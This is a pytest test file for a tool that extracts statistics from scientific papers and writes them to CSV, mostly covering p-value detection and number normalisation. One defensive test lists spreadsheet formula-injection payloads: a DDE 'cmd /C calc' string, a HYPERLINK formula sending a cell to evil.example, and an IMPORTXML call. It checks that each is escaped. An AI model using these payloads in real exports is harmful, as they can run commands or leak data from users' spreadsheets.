"""``bibr statistics``: the statistics of saved exports, each with its sentence, as a CSV file."""

from __future__ import annotations

import csv
import io
import json
from pathlib import Path

import pytest

from bibr.local.cli.parser import _build_parser

INSPECT = Path(__file__).parent / "fixtures" / "inspect_full_export.json"


def _run(*argv: str) -> int:
    from bibr.local.cli.statistics_csv import run_statistics

    return run_statistics(_build_parser().parse_args(["statistics", *argv]))


def _paper(paper_id: str, sentences: list[dict], stats: list[dict], **extra) -> dict:
    data = json.loads(INSPECT.read_text())
    data["paper_id"] = paper_id
    data["source"]["file_name"] = f"{paper_id}.pdf"
    data["table"] = []
    data["text"] = [
        {
            "text_id": position,
            "paragraph_id": position,
            "section_id": 3,
            "page_number": 7,
            "kind": "body",
            "formatted": None,
            **sentence,
        }
        for position, sentence in enumerate(sentences, start=1)
    ]
    data["stat"] = [
        {
            "stat_id": position,
            "text_id": 1,
            "grp_id": 1,
            "verbatim": None,
            "df": None,
            "comp": "=",
            **stat,
        }
        for position, stat in enumerate(stats, start=1)
    ]
    data.update(extra)
    return data


@pytest.fixture
def results(tmp_path: Path) -> Path:
    """Two papers, one of them without a statistic, as ``bibr chew -o`` leaves them."""
    folder = tmp_path / "results"
    folder.mkdir()
    voles = _paper(
        "voles",
        [
            {"text": "Trust was higher after grooming, t(28) = 2.10, p = .045, χ² ≤ 3."},
            {"text": "* p < .05, two-tailed.", "section_id": None, "kind": "footnote"},
        ],
        [
            {"lhs": "t", "df": "28", "rhs": "2.10", "verbatim": "t(28) = 2.10"},
            {"lhs": "p", "rhs": ".045", "verbatim": "p = .045"},
            {"lhs": "χ²", "comp": "≤", "rhs": "3", "grp_id": 2},
            {"lhs": "p", "comp": "<", "rhs": ".05", "text_id": 2, "grp_id": 3},
        ],
        table=json.loads(INSPECT.read_text())["table"],
    )
    (folder / "voles.json").write_text(json.dumps(voles), encoding="utf-8")
    (folder / "voles.json.receipt.json").write_text(json.dumps({"paper_id": "voles"}))
    review = _paper("review", [{"text": "We review the literature."}], [])
    (folder / "review.json").write_text(json.dumps(review), encoding="utf-8")
    return folder


def _rows(path: Path) -> list[dict]:
    return list(csv.DictReader(io.StringIO(path.read_bytes().decode("utf-8-sig"))))


def test_each_statistic_is_a_row_with_its_paper_page_and_sentence(results, tmp_path, capsys):
    out = tmp_path / "statistics.csv"
    assert _run(str(results), "-o", str(out)) == 0
    rows = _rows(out)
    assert rows[0] == {
        "paper_id": "voles",
        "file": "voles.pdf",
        "doi": "10.1234/example.5678",
        "page": "7",
        "section": "Discussion",
        "place": "body",
        "group": "1",
        "statistic": "t",
        "df": "28",
        "comparator": "=",
        "value": "2.10",
        "printed": "t(28) = 2.10",
        "sentence": "Trust was higher after grooming, t(28) = 2.10, p = .045, χ² ≤ 3.",
    }
    assert [row["statistic"] for row in rows] == ["t", "p", "χ²", "p"]
    # A note under a table is told apart from a result.
    assert (rows[3]["place"], rows[3]["section"]) == ("footnote", "")
    assert "4 statistics from 2 papers" in capsys.readouterr().err


def test_a_statistic_without_its_printed_form_is_put_together(results, tmp_path):
    out = tmp_path / "statistics.csv"
    _run(str(results), "-o", str(out))
    assert _rows(out)[2]["printed"] == "χ² ≤ 3"


def test_excel_reads_the_file_as_utf_8(results, tmp_path):
    out = tmp_path / "statistics.csv"
    _run(str(results), "-o", str(out))
    # Without this mark, Excel takes the letters for the old code page of the computer.
    assert out.read_bytes().startswith(b"\xef\xbb\xbfpaper_id,file,")


def test_p_values_alone(results, tmp_path, capsys):
    out = tmp_path / "p-values.csv"
    assert _run(str(results), "-o", str(out), "--p-values") == 0
    assert [row["printed"] for row in _rows(out)] == ["p = .045", "p < .05"]
    assert "2 p-values from 2 papers" in capsys.readouterr().err


@pytest.mark.parametrize(
    ("name", "value", "is_one"),
    [
        ("p", ".045", True),
        ("P", "5 × 10⁻⁸", True),
        ("ps", ".05", True),
        ("p-values", "0.05", True),
        ("P value", "5%", True),
        ("p_FDR", ".025", True),
        ("Pfor trend", "0.569", True),
        ("PΔM", "1.3E−05", True),
        ("PHQ", "10", False),
        ("PSQI", "8", False),
        ("t", ".045", False),
        ("Poisson", "~3 per 30 min", False),
        ("PT-EXT", "63.4%", False),
        ("padj", "0.006", True),
        ("PCLOSE", ".990", True),
        ("Pembryo-weight", "0.002", True),
        ("PABAK", "0.37", False),
        ("PRE", ".051", False),
        ("PP4", "0.9", False),
        ("pseudo-R2", ".21", False),
        ("Pearson correlation coefficient", "0.8", False),
        ("posterior probability", "0.56", False),
        ("PR", "0.85", False),
        ("PNFI", "0.72", False),
        ("PCFI", ".80", False),
        ("PGFI", "0.65", False),
        ("PAR", "0.12", False),
        ("PLR", "0.9", False),
        ("POR", "0.62", False),
        ("PIC", "0.37", False),
        ("PM", "0.31", False),
        ("PC1", "0.45", False),
        ("PD", "0.97", False),
        ("pd", "0.98", False),
        ("PI", "0.33", False),
        ("pi", "0.4", False),
        ("phi", ".21", False),
        ("Phi", "0.21", False),
        ("psi", ".9", False),
        ("pη²", ".12", False),
        ("pH", "0.9", False),
        ("pKa", "0.5", False),
        ("P@10", "0.5", False),
        ("Pr", "0.4", False),
        ("PS", "80", False),
        ("PST", "0.02", False),
        ("Pst", "0.02", False),
        ("p", "-0.3", False),
        ("Pmeta", "3.2 × 10^-5", True),
        ("Pmeta", "3.2 × 10^{-5}", True),
        ("Pmeta", "3.2 × 10−5", True),
        ("Pmeta", "3.2E-5", True),
        ("Pmeta", "5e−8", True),
        ("P for trend", "0.04", True),
        ("Pinteraction", "0.04", True),
        ("P_BH", "0.04", True),
        ("P.", "0.04", True),
        ("p's", "0.04", True),
        ("Pr(>|t|)", "0.002", True),
        ("pERK", "0.4", False),
        ("p-tau", "0.5", False),
        ("p53", "0.6", False),
        ("P", "1e2", False),
        ("p", "20e-1", False),
        ("p", "20 × 10^-1", False),
        ("p", "0,005 × 10^-2", True),
        ("p", "0,001", True),
        ("p", "0,045", True),
        ("p", "1.2e-5", True),
    ],
)
def test_what_counts_as_a_p_value(name, value, is_one):
    from bibr.export.spreadsheet import is_p_value

    assert is_p_value({"lhs": name, "rhs": value}) is is_one


def test_papers_without_a_statistic_are_named(results, tmp_path, capsys):
    _run(str(results), "-o", str(tmp_path / "statistics.csv"))
    assert "None found in review" in " ".join(capsys.readouterr().err.split())


def test_it_says_what_the_list_leaves_out(results, tmp_path, capsys):
    """Without this, a count of alphas or p-values looks complete."""
    _run(str(results / "review.json"), "-o", str(tmp_path / "review.csv"))
    err = " ".join(capsys.readouterr().err.split())
    assert 'Not in this list: values in words, such as "α was .94", and numbers' in err
    assert "only in a table or a formula" in err


def test_standard_output_is_plain_csv(results, capsysbinary):
    assert _run(str(results)) == 0
    out = capsysbinary.readouterr().out
    assert out.startswith(b"paper_id,file,")
    assert "χ²".encode() in out
    assert b"\r\r\n" not in out


def test_the_file_name_ends_in_csv(results, tmp_path, capsys):
    out = tmp_path / "statistics.xlsx"
    assert _run(str(results), "-o", str(out)) == 2
    assert not out.exists()
    err = " ".join(capsys.readouterr().err.split())
    assert "statistics.csv" in err
    assert "Excel" in err


def test_without_a_result_it_says_what_to_pass(tmp_path, capsys):
    empty = tmp_path / "empty"
    empty.mkdir()
    assert _run(str(empty), "-o", str(tmp_path / "statistics.csv")) == 2
    err = capsys.readouterr().err
    assert "No JSON exports found" in err
    assert "bibr statistics results/ -o statistics.csv" in err


def test_a_paper_instead_of_a_result_is_explained(tmp_path, capsys):
    pdf = tmp_path / "paper.pdf"
    pdf.write_bytes(b"%PDF-1.7")
    assert _run(str(pdf), "-o", str(tmp_path / "statistics.csv")) == 1
    assert "bibr chew" in capsys.readouterr().err


def test_a_file_that_is_open_elsewhere_is_one_line(results, tmp_path, monkeypatch, capsys):
    """Excel on Windows keeps an open file from being replaced."""
    from bibr.export import spreadsheet

    def refuse(*_args, **_kwargs):
        raise PermissionError(13, "The process cannot access the file", "statistics.csv")

    monkeypatch.setattr(spreadsheet.os, "replace", refuse)
    assert _run(str(results), "-o", str(tmp_path / "statistics.csv")) == 1
    err = " ".join(capsys.readouterr().err.split())
    assert "Close it in Excel" in err
    assert list(tmp_path.glob(".*tmp*")) == []


@pytest.mark.parametrize(
    ("cell", "written"),
    [
        ('=HYPERLINK("http://example.org")', '\'=HYPERLINK("http://example.org")'),
        ("@SUM(A1)", "'@SUM(A1)"),
        ("+cmd|' /C calc'!A0", "'+cmd|' /C calc'!A0"),
        ("-2+3+cmd|' /C calc'!A0", "'-2+3+cmd|' /C calc'!A0"),
        ("=", "="),
        ("-0.12*", "-0.12*"),
        ("-.25 (0.05)", "-.25 (0.05)"),
        ("−.25", "−.25"),
        ("--", "--"),
        ("+", "+"),
        (None, ""),
        (3, "3"),
        ("-1+1", "'-1+1"),
        ("+1+1", "'+1+1"),
        ("-1-1", "'-1-1"),
        ("-(1+1)", "'-(1+1)"),
        (
            '-1+HYPERLINK("http://evil.example/?"&A1,"x")',
            '\'-1+HYPERLINK("http://evil.example/?"&A1,"x")',
        ),
        ('+1*IMPORTXML("http://evil","//a")', '\'+1*IMPORTXML("http://evil","//a")'),
        ("-5*A1", "'-5*A1"),
        ("-1/A2", "'-1/A2"),
        ("+1+$B$2", "'+1+$B$2"),
        ("-0.5 + sheet!A1", "'-0.5 + sheet!A1"),
        ("＝1+1", "'＝1+1"),
        ("＋1+cmd", "'＋1+cmd"),
        ("－1+1", "'－1+1"),
        ("＠SUM(A1)", "'＠SUM(A1)"),
        ("+1/-2", "'+1/-2"),
        ("+1%+2", "'+1%+2"),
        ("+1--2", "'+1--2"),
        ("+1&2", "'+1&2"),
        ("-5e-08", "-5e-08"),
        ("-1.2 [-2.0, -0.4]", "-1.2 [-2.0, -0.4]"),
    ],
)
def test_text_of_a_paper_never_runs_as_a_formula(cell, written):
    """A PDF can come from anyone, and a spreadsheet runs a cell that starts with "="."""
    from bibr.export.spreadsheet import csv_cell

    assert csv_cell(cell) == written


def test_csv_cell_stays_linear_on_long_signed_strings():
    import time

    from bibr.export.spreadsheet import csv_cell, statistics_rows

    for payload in (
        "-1 " + "a" * 40_000,
        "-" + " " * 60_000 + "x",
        " " * 3_000 + "-" + " " * 3_000 + "x",
        "-1" + "*" * 60_000 + "x",
    ):
        t0 = time.perf_counter()
        escaped = csv_cell(payload)
        elapsed = time.perf_counter() - t0
        assert escaped == f"'{payload}"
        assert elapsed < 0.2

    t0 = time.perf_counter()
    list(statistics_rows({"stat": [{"lhs": "t", "comp": "=", "rhs": " " * 3_000 + "x"}]}))
    assert time.perf_counter() - t0 < 0.2
    assert csv_cell("-1,234.5") == "-1,234.5"
    assert csv_cell("-0.4619*** (0.1132)") == "-0.4619*** (0.1132)"
    assert csv_cell("-0.46** [−0.61, −0.31]") == "-0.46** [−0.61, −0.31]"
    assert csv_cell("-0.46† (0.11)") == "-0.46† (0.11)"
    assert csv_cell("-0.12*(0.03)") == "'-0.12*(0.03)"
    assert csv_cell("-0.46*** (0.11)*3") == "'-0.46*** (0.11)*3"


def test_decimal_commas_ranges_and_scientific_p_values_end_to_end():
    """End-to-end EquationExtractor -> write_statistics coverage for tricky numeric forms."""
    from bibr.export.spreadsheet import write_statistics
    from bibr.extract.equation_extractor import EquationExtractor
    from bibr.paper_contents import PaperSentence

    cases = [
        ("p = 0,001", "0.001", True),
        ("p = 0,045", "0.045", True),
        ("r = 0,123", "0.123", False),
        ("n = 10–20", "10–20", False),
        ("p = 0,005 × 10^-2", "0.005e-2", True),
        ("P = 1e2", "1e2", False),
        ("p = 20e-1", "20e-1", False),
        ("p = 1.2e-5", "1.2e-5", True),
        ("p = ,05", ".05", True),
        ("p = ,005", ".005", True),
        ("p = 1,234 × 10^-5", "1.234e-5", True),
        ("p = 10⁻5", "1e-5", True),
        ("p = 10⁻²0", "1e-20", True),
        ("p = 10⁻¹2", "1e-12", True),
        ("p = 2×10⁻5", "2e-5", True),
        ("p = 2×10⁻²0", "2e-20", True),
        ("p = 4×10-²0", "4e-20", True),
        ("p = 10⁻⁵", "1e-5", True),
    ]
    extractor = EquationExtractor()
    for text, expected_value, expected_is_p in cases:
        extracted = extractor.extract_from_sentences(
            [PaperSentence(1, text, 1, 1)], [], repair_glitches=True
        )
        assert len(extracted) == 1, f"failed to extract {text!r}: {extracted!r}"
        eq = extracted[0]
        payload = {
            "paper_id": "probe",
            "schema_version": "13.0",
            "text": [{"text_id": 1, "page_number": 1, "kind": "body", "text": text}],
            "stat": [
                {
                    "stat_id": 1,
                    "text_id": 1,
                    "grp_id": 1,
                    "lhs": eq.lhs,
                    "df": eq.df,
                    "comp": eq.comp,
                    "rhs": eq.rhs,
                    "verbatim": text,
                }
            ],
        }
        buf_all = io.StringIO(newline="")
        write_statistics([payload], buf_all, p_values_only=False)
        rows_all = list(csv.DictReader(io.StringIO(buf_all.getvalue())))
        assert [r["value"] for r in rows_all] == [expected_value], text

        buf_p = io.StringIO(newline="")
        write_statistics([payload], buf_p, p_values_only=True)
        rows_p = list(csv.DictReader(io.StringIO(buf_p.getvalue())))
        assert (len(rows_p) == 1) is expected_is_p, text


def test_decimal_comma_paper_ambiguity_and_ranges():
    from bibr.export.spreadsheet import statistics_rows

    def values(*stats: tuple[str, str]) -> list[str]:
        paper = {
            "paper_id": "x",
            "stat": [{"lhs": name, "comp": "=", "rhs": v} for name, v in stats],
        }
        return [row[10] for row in statistics_rows(paper)]

    assert values(("p", "0,045"), ("p", "0,001"), ("d", "−0,125")) == ["0.045", "0.001", "-0.125"]
    # A paper with unambiguous decimal commas leaves "2,117" unchanged.
    assert values(("p", "0,045"), ("t", "2,117")) == ["0.045", "2,117"]
    # Without decimal commas, thousands separators become plain integers (including multi-group).
    assert values(("n", "20,000"), ("n", "1,234"), ("n", "1,234,567")) == [
        "20000",
        "1234",
        "1234567",
    ]
    # Ranges are never mangled into powers of ten, while true minus / p-value / superscript powers work.
    assert values(("n", "10–16"), ("n", "10-12"), ("age", "10 – 20")) == [
        "10–16",
        "10-12",
        "10 – 20",
    ]
    assert values(("p", "10-5"), ("p", "10–5"), ("μ", "10−7"), ("x", "10⁻⁸")) == [
        "1e-5",
        "1e-5",
        "1e-7",
        "1e-8",
    ]
    # Mixed superscript/ASCII powers of ten are also normalized and counted as p-values.
    assert values(("p", "4×10-²0"), ("p", "10⁻5")) == ["4e-20", "1e-5"]
    from bibr.export.spreadsheet import is_p_value

    assert is_p_value({"lhs": "p", "rhs": "4×10-²0"}) is True
    assert is_p_value({"lhs": "p", "rhs": "10⁻5"}) is True
    # Welch's F and Fchange separate multi-value dfs cleanly.
    paper_f = {
        "paper_id": "f",
        "stat": [
            {"lhs": "Fchange", "df": "1,234", "comp": "=", "rhs": "3.1"},
            {"lhs": "Welch's F", "df": "2,123", "comp": "=", "rhs": "4.2"},
        ],
    }
    assert [row[8] for row in statistics_rows(paper_f)] == ["1, 234", "2, 123"]

    # Decimal-comma paper with scientific mantissas: both display and p-value filter agree.
    from bibr.export.spreadsheet import write_statistics

    eu_paper = {
        "paper_id": "eu",
        "schema_version": "13.0",
        "text": [{"text_id": 1, "page_number": 1, "kind": "body", "text": "eu"}],
        "stat": [
            {"stat_id": 1, "text_id": 1, "grp_id": 1, "lhs": "p", "comp": "=", "rhs": "0,045"},
            {
                "stat_id": 2,
                "text_id": 1,
                "grp_id": 1,
                "lhs": "p",
                "comp": "=",
                "rhs": "1,234 × 10^-2",
            },
            {"stat_id": 3, "text_id": 1, "grp_id": 1, "lhs": "p", "comp": "=", "rhs": "1,234e-2"},
            {"stat_id": 4, "text_id": 1, "grp_id": 1, "lhs": "p", "comp": "=", "rhs": ",05"},
        ],
    }
    buf = io.StringIO(newline="")
    write_statistics([eu_paper], buf, p_values_only=True)
    eu_rows = list(csv.DictReader(io.StringIO(buf.getvalue())))
    assert [r["value"] for r in eu_rows] == ["0.045", "1.234e-2", "1.234e-2", ".05"]


def test_the_command_is_on_the_help_screen():
    from bibr.local.cli import ui

    assert "statistics" in ui._COMMAND_ORDER
    args = _build_parser().parse_args(["statistics", "results/"])
    assert (args.inputs, args.out, args.p_values) == (["results/"], None, False)


def test_spreadsheet_normalizes_numbers_and_multi_df_while_keeping_printed(tmp_path):
    """Typographic minus signs, spaced hyphens, scientific notation and compact df pairs
    become spreadsheet-safe while ``printed`` preserves the original notation."""
    paper = _paper(
        "nums",
        [
            {
                "text": "Results were F(1,24) = 4.20, r = −0.23, d = - 0.40, p = 3.2 × 10^-5, b = 0,05."
            }
        ],
        [
            {"lhs": "F", "df": "1,24", "rhs": "4.20", "verbatim": "F(1,24) = 4.20"},
            {"lhs": "F", "df": "1,234", "rhs": "5.10", "verbatim": "F(1,234) = 5.10"},
            {"lhs": "t", "df": "1,234", "rhs": "2.00", "verbatim": "t(1,234) = 2.00"},
            {"lhs": "r", "rhs": "−0.23", "verbatim": "r = −0.23"},
            {"lhs": "d", "rhs": "- 0.40", "verbatim": "d = - 0.40"},
            {"lhs": "p", "rhs": "3.2 × 10^-5", "verbatim": "p = 3.2 × 10^-5"},
            {"lhs": "b", "rhs": "0,05", "verbatim": "b = 0,05"},
        ],
    )
    src = tmp_path / "nums.json"
    src.write_text(json.dumps(paper), encoding="utf-8")
    out = tmp_path / "nums.csv"

    assert _run(str(src), "-o", str(out)) == 0
    rows = _rows(out)

    assert [(r["df"], r["value"], r["printed"]) for r in rows] == [
        ("1, 24", "4.20", "F(1,24) = 4.20"),
        ("1, 234", "5.10", "F(1,234) = 5.10"),
        ("1,234", "2.00", "t(1,234) = 2.00"),
        ("", "-0.23", "r = −0.23"),
        ("", "-0.40", "d = - 0.40"),
        ("", "3.2e-5", "p = 3.2 × 10^-5"),
        ("", "0.05", "b = 0,05"),
    ]
    for row in rows:
        float(row["value"])


def test_named_p_values_extracted_end_to_end_to_p_values_csv():
    """Actual EquationExtractor -> equation_span -> write_statistics(p_values_only=True)
    for named and plural p-values in realistic prose and parenthesized results."""
    from bibr.export.spans import SpanLocator, equation_span
    from bibr.export.spreadsheet import write_statistics
    from bibr.extract.equation_extractor import EquationExtractor
    from bibr.paper_contents import PaperSection, PaperSentence

    sentences = [
        PaperSentence(
            1,
            "Higher intake increased risk across quartiles (OR = 1.45, 95% CI = [1.10, 1.91], "
            "P for trend = 0.03) and differed by sex (P for interaction = 0.02).",
            1,
            1,
        ),
        PaperSentence(
            2,
            "Across every subgroup comparison, all ps < .001 even after adjustment.",
            1,
            2,
        ),
        PaperSentence(
            3,
            "The meta-analysis locus was significant (Pinteraction = 0.03; "
            "Pmeta = 3.2 × 10−5; P for heterogeneity = 0.41).",
            1,
            3,
        ),
        PaperSentence(
            4,
            "Bei der Trendanalyse zeigte sich P for trend = 0,03, all ps < 0,001, "
            "Pmeta = 3,2 × 10−5.",
            1,
            4,
        ),
        PaperSentence(
            5,
            "Fit indices and covariates were acceptable (PR = 0.85, PNFI = 0.72, PCFI = .80, "
            "PGFI = 0.65, PAR = 0.12, PS = 80, Pst = 0.02, Pr = 0.40) at pH = 7.4 and pH = 0.9.",
            1,
            5,
        ),
    ]
    sections = [
        PaperSection(0, "Root", 0, None),
        PaperSection(1, "Results", 1, 0),
    ]
    extracted = EquationExtractor().extract_from_sentences(
        sentences, sections, repair_glitches=True
    )
    texts = {s.text_id: s.text for s in sentences}
    locator = SpanLocator(texts, shared=False)
    stats = []
    for stat_id, eq in enumerate(extracted, start=1):
        span = equation_span(locator, eq, text_id=eq.text_id)
        verbatim = texts[eq.text_id][span[0] : span[1]] if span else None
        stats.append(
            {
                "stat_id": stat_id,
                "text_id": eq.text_id,
                "grp_id": eq.grp_id,
                "lhs": eq.lhs,
                "df": eq.df or None,
                "comp": eq.comp,
                "rhs": eq.rhs,
                "verbatim": verbatim,
            }
        )
    payload = {
        "paper_id": "named-p-probe",
        "schema_version": "13.0",
        "source": {"file_name": "named-p-probe.pdf"},
        "metadata": {"doi": "10.1234/named.p"},
        "section": [{"section_id": 1, "header": "Results"}],
        "text": [
            {
                "text_id": s.text_id,
                "page_number": 1,
                "section_id": s.section_id,
                "kind": "body",
                "text": s.text,
            }
            for s in sentences
        ],
        "stat": stats,
    }

    buf = io.StringIO(newline="")
    report = write_statistics([payload], buf, p_values_only=True)
    rows = list(csv.DictReader(io.StringIO(buf.getvalue())))

    assert report.statistics == len(rows)
    assert [(r["statistic"], r["comparator"], r["value"], r["printed"]) for r in rows] == [
        ("P for trend", "=", "0.03", "P for trend = 0.03"),
        ("P for interaction", "=", "0.02", "P for interaction = 0.02"),
        ("ps", "<", ".001", "ps < .001"),
        ("Pinteraction", "=", "0.03", "Pinteraction = 0.03"),
        ("Pmeta", "=", "3.2e-5", "Pmeta = 3.2 × 10−5"),
        ("P for heterogeneity", "=", "0.41", "P for heterogeneity = 0.41"),
        ("P for trend", "=", "0.03", "P for trend = 0,03"),
        ("ps", "<", "0.001", "ps < 0,001"),
        ("Pmeta", "=", "3.2e-5", "Pmeta = 3,2 × 10−5"),
    ]
    # None of the non-p-value measures in sentence 5 may appear in p-values CSV.
    assert not any(r["sentence"] == sentences[4].text for r in rows)
